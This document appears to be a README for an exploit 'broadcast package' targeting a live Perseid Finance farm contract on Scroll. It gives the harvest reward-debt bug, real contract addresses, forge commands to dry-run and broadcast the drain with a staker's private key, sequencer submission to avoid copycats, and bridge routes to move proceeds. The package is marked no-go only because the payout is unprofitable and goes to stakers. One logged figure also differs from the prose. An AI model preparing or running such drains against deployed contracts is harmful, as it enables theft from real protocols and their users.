# EX-289 Perseid Finance harvest reward-debt drain — guarded broadcast package

**Verdict: NO-GO (`no_go`)** — the repeated-`harvest()` reward-debt bug is real and
fork-proven at Scroll block **37384070** (2026-12-30T01:35:15Z): 5 calls drain the
farm's entire **18,480,744.311445967855686808 PED** balance. **But the payout always
goes to the existing staker `to` address; a fresh address has zero stake and cannot
create one (`tokenPerBlock()==0`; `deposit`/`withdraw` revert `"Farm: not start yet"`).**
There is no permissionless attacker path without an existing staker's private key.

**Second decisive blocker:** even the staker's realizable value is capped by the only
PED market, the iZiSwap PED/USDT pool `0x47ED4E0a52716e91a4F37914b04B2252B5B5fcDF`,
which holds **4.817651 USDT** and 9,959,121.466 PED with zero active liquidity
(`state()` liquidity/liquidityX = 0). That is < $5 gross before gas/bridge. This
package is complete for audit/reproduction; do NOT broadcast blindly.

## Pinned state

- Chain: **Scroll** (chain id **534352**). Note: `pocs/INDEX.csv` row says "BSC",
  which is wrong; the farm code is on Scroll and has 0 bytes on BSC.
- Pinned block: **37384070** (`hash 0x4ebc8453564017a5161f4e134b14799e7bf84c46d7adffc2c86018240d2761d2`,
  timestamp **2026-12-30T01:35:15Z**)
- Farm proxy `0xC692CA3066C84012C616989Bc7fD9659f16DDCFd` → EIP-1967 impl
  `0x55fc34Fca0756B3E2D605000E5AeacB196DC6C90` (unchanged, runtime hash
  `0x1f5ec69ecb33afbaf53c97313923e8cbd9672f08e9b6cba8a0fd3c21b4c7ba19`, 22,416 B).
- Bug: `pendingRewardToken` returns `accrued - rewardDebt/5` in the
  `accrued <= rewardDebt` branch instead of 0, and repeated harvest calls do not
  advance `rewardDebt`. After the first 92,300.103446639784131891 PED payout, each
  call pays 5,133,129.587268738084548006 PED until farm balance is zero.
- Fresh fork proof (`../evidence/forge_fresh_poc.log` &
  `../evidence/broadcast_dryrun.log`): KEEPER calling `harvest(1, staker)` gets 0;
  staker receives all 18,480,744.311445967855686808 PED in 5 calls; fresh
  `deposit`/`withdraw` revert `"Farm: not start yet"`; fresh `harvest` pays 0.

## Addresses (Scroll, chain id 534352)

| Role | Address |
|---|---|
| Farm proxy | `0xC692CA3066C84012C616989Bc7fD9659f16DDCFd` |
| Farm implementation | `0x55fc34Fca0756B3E2D605000E5AeacB196DC6C90` |
| PED token (fixed 50M supply) | `0xfeC65bFB6e5BbCC9ab8aE98f62A8AaB2EA51c495` |
| Pool-1 vault (PED custody) | `0x5b3e4986Ff936e990edA27E47b1D80FdBC80A12e` |
| Example existing pool-1 staker | `0x37F3aCc2Da7A3749a982Ab364F2e7f340476d67A` |
| iZiSwap PED/USDT pool | `0x47ED4E0a52716e91a4F37914b04B2252B5B5fcDF` |
| USDT (Scroll) | `0xf55BEC9cafDbE8730f096Aa55dad6D22d44099Df` |
| Aave V3 Scroll Pool | `0x11fCfe756c05AD438e312a7fd934381537D3cFfe` |
| Aave V3 Scroll Provider | `0x69850D0B276776781C063771b161bd8894BCdD04` |

## Env vars (names only; never commit values)

| Env | Purpose |
|---|---|
| `RPC_URL` | Scroll RPC for read-only preflight/dry-run; default `https://scroll-rpc.publicnode.com` |
| `PRIVATE_KEY` | 0x-prefixed 32-byte **existing staker** key, broadcast only, read by `vm.envUint` only when `DRY_RUN=false` |
| `PRIVATE_RPC_URL` | Scroll sequencer/own RPC used for broadcast; chain id must be 534352 |
| `CONFIRM_BROADCAST` | Must be exactly `YES_BROADCAST_EX-289` for `--broadcast` |

Dry-run needs no key and simulates the known staker via `vm.prank` on a fork. Real
broadcast aborts unless the env key's address has `getUserInfo(1, signer).amount > 0`.

## Exact commands

```bash
cd execution-campaign/reports/EX-289-perseid-finance-farm-harvest-drain/broadcast

# 1) Default dry-run (fork at block 37384070; no key, no broadcast; simulates the
#    existing staker to prove the bug and also runs negative controls)
./submit.sh --dry-run
# equivalently:
DRY_RUN=true forge script script/Exploit.s.sol:ExploitScript \
  --fork-url "https://scroll-rpc.publicnode.com" --fork-block-number 37384070 \
  --gas-limit 30000000 -vv

# 2) Broadcast — ONLY possible if you already control one of the existing staker keys:
export RPC_URL="https://scroll-rpc.publicnode.com"
export PRIVATE_KEY="0x..."                 # existing staker key; never write to file
export PRIVATE_RPC_URL="https://rpc.scroll.io"
export CONFIRM_BROADCAST="YES_BROADCAST_EX-289"
./submit.sh --broadcast
```

## Expected dry-run output (verified in `../evidence/broadcast_dryrun.log`)

```
EX289 chain_id: 534352
EX289 block: 37384070
EX289 dry_run: true
EX289 farm_PED_before: 18480744311445967855686808
EX289 pending_first_call: 92300103446629784131891
EX289 fresh_caller_PED_after: 0
EX289 fresh_deposit_withdraw_revert: true
EX289 harvest_call: 1
EX289 paid_to_staker: 92300103446629784131891
...
EX289 harvest_call: 5
EX289 paid_to_staker: 2989055446193123817910899
EX289 farm_PED_left: 0
EX289 calls_used: 5
EX289 staker_gain: 18480744311445967855686808
```

Note `fresh_caller_PED_after: 0`: the permissionless caller receives nothing. Only
`staker_gain` (to `to` = staker) is paid. Any fresh account attempting the same call
gets 0; `deposit`/`withdraw` revert `"Farm: not start yet"`.

## Preflight checks and abort conditions

1. RPC chain id must be **534352** (Scroll).
2. Farm EIP-1967 implementation slot must equal `0x55fc34...`; upgrade aborts.
3. `tokenPerBlock()` must be `0`; change aborts.
4. `PED.balanceOf(FARM) > 0`; zero aborts.
5. Broadcast: `getUserInfo(1, signer).amount > 0` required; fresh keys abort with
   `EX289 NO-GO: beneficiary has zero stake; fresh deposits disabled`.
6. Broadcast: `CONFIRM_BROADCAST=YES_BROADCAST_EX-289`, `PRIVATE_KEY`, and
   `PRIVATE_RPC_URL` env required; sender needs ≥0.0001 ETH for gas.
7. No key is printed; script reads key only from env in `DRY_RUN=false` path.

## Private mempool / ordering

Scroll is a centralized-sequencer zkEVM; **no public pending-tx mempool and no
Flashbots Protect / MEV Blocker endpoint** is available. Transactions go to the
sequencer's private transaction queue (FCFS) via the official RPC
`https://rpc.scroll.io`; use that or your own node. Copycat risk is nil for
proceeds because only the staker `to` address can receive PED; a copycat cannot
redirect the payout. For a cooperating staker, submit directly to the sequencer
RPC; there is no bundle API.

## Cross-chain funding / repatriation (ETH treasury)

- **ETH → Scroll:** Relay quote `0.001 ETH` ($1.541492) → `0.000959874053236407 ETH`
  on Scroll (out $1.479638, impact $0.061854, ETA ~2 min, chain 1→534352);
  `0.01 ETH` → `0.009946374053236407 ETH` (impact $0.082664). Fallback: official
  Scroll bridge `L1GatewayRouter 0xF8B1378579659D8F7EE5f3C929c2f3E332E41Fd6`
  (`depositETH`, L1 gas + small L2 message fee; slower proof); then CEX withdrawal
  (KYC). Gas token is native ETH on Scroll, so no wrap needed.
- **Scroll → ETH:** Relay quote `0.001 ETH` ($1.541492) → `0.000984528296703747 ETH`
  on Ethereum (out $1.517642, impact $0.023850, ETA ~4 min). Fallback: official
  Scroll bridge `L2GatewayRouter 0x4C0926FF5252A435FD19e10ED15e5a249Ba19d79` /
  L2 messenger withdrawal (proof + finalization delay), or CEX. USDC Scroll→Ethereum
  Relay quote 5 USDC → 4.948731 (fee $0.05092).
- **PED exit:** only iZiSwap PED/USDT pool `0x47ED4E0a...` holds 4.817651 USDT
  (raw `4982f3` = 4,817,651) and 9,959,121.466 PED, but `state()` shows active
  liquidity/liquidityX = 0. Even ignoring zero active liquidity and gas, the pool's
  entire USDT balance is only **$4.817651** (< $5). There is no other PED market;
  CoinGecko's ~$0.01969 mark is a pool-balance-derived illusion (9.96M PED × mark
  ≈ $197k) with $0 24h volume and cannot be cashed out. Realizable value for the
  18.48M PED is therefore at most $4.817651 USDT gross, and only to the staker.

## Rollback / exit plan

Each `harvest(1, staker)` is an independent atomic transaction; if a later call
reverts, earlier calls already transferred PED to the staker and no funds are stuck
in the script. There is no principal at risk (no flashloan/collateral); worst-case
loss is Scroll gas + bridge dust (<$0.01 L2 gas + ~$0.06 Relay fee if funding from
ETH). The exploit cannot be executed by an attacker key at all, so there is no
attacker position to unwind.

## Explorer links

- Scrollscan farm: https://scrollscan.com/address/0xC692CA3066C84012C616989Bc7fD9659f16DDCFd
- Implementation: https://scrollscan.com/address/0x55fc34Fca0756B3E2D605000E5AeacB196DC6C90
- PED token: https://scrollscan.com/address/0xfeC65bFB6e5BbCC9ab8aE98f62A8AaB2EA51c495
- iZiSwap pool: https://scrollscan.com/address/0x47ED4E0a52716e91a4F37914b04B2252B5B5fcDF
- Staker: https://scrollscan.com/address/0x37F3aCc2Da7A3749a982Ab364F2e7f340476d67A
